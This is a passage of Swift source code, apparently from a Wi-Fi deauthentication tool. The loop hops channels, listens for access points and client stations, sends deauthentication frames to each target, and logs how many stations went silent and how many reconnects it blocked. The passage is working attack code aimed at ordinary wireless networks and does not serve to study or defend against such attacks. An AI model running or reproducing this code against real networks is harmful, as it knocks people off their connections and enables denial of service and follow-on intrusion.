                    // Match the traffic seen on this channel against the access points, now that they are known.
                    for fr in heardFrames { note(fr, aps: cachedAPs) }
                    for (key, ap) in heard where !isExcluded(bssid: ap.mac, ssid: ssidOf[key] ?? "") {
                        try hit(key: key, ap: ap.mac)
                    }
                }
            }
            sentThisCycle = 0
            var attackedNames: [String] = []
            let targets = fixed.isEmpty ? cachedAPs : Dictionary(uniqueKeysWithValues: fixed.map { (macString($0), (mac: $0, ch: chansInRange[0])) })
            for (ch, group) in Dictionary(grouping: targets, by: { $0.value.ch }) {
                if Date() >= deadline { break }
                try chip.setChannel(ch)
                // Watch the air for a moment: learn stations and follow up on anyone re-authenticating.
                let listenEnd = Date().addingTimeInterval(0.12)
                while Date() < listenEnd {
                    for f in try rx.poll(timeout: 0.03) where !f.crcError { note(f.frame, aps: targets); watch(f.frame, seen: &seenNow) }
                }
                for (key, ap) in group where !isExcluded(bssid: ap.mac, ssid: ssidOf[key] ?? "") {
                    try hit(key: key, ap: ap.mac)
                    if let name = ssidOf[key], !name.isEmpty, !attackedNames.contains(name) { attackedNames.append(name) }
                }
            }
            chip.flushTX(timeout: 1.0)
            let names = Array(attackedNames.prefix(3))
            let stationCount = cachedClients.values.reduce(0) { $0 + $1.count }
            // Stations that were talking last cycle and went fully silent this one: the deauth bit.
            let dropped = cycle > 1 ? prevSeen.subtracting(seenNow).count : 0
            prevSeen = seenNow
            print("  cycle \(cycle): \(targets.count) access point(s), \(stationCount) station(s), \(sentThisCycle) frame(s)"
                  + ", \(reconnThisCycle) reconnect(s) blocked, \(dropped) station(s) went silent"
                  + (names.isEmpty ? "" : " [\(names.joined(separator: ", "))]"))
            reconnThisCycle = 0
            if Date() < deadline { usleep(repeatMs * 1000) }
        }
        print("done: \(sent) deauthentication frame(s) over \(cycle) cycle(s), \(knownClients.count) station(s) seen, \(reconnBlocked) reconnect(s) blocked")
    } catch { fail("FAIL: \(error)") }

default:
    usage()
}
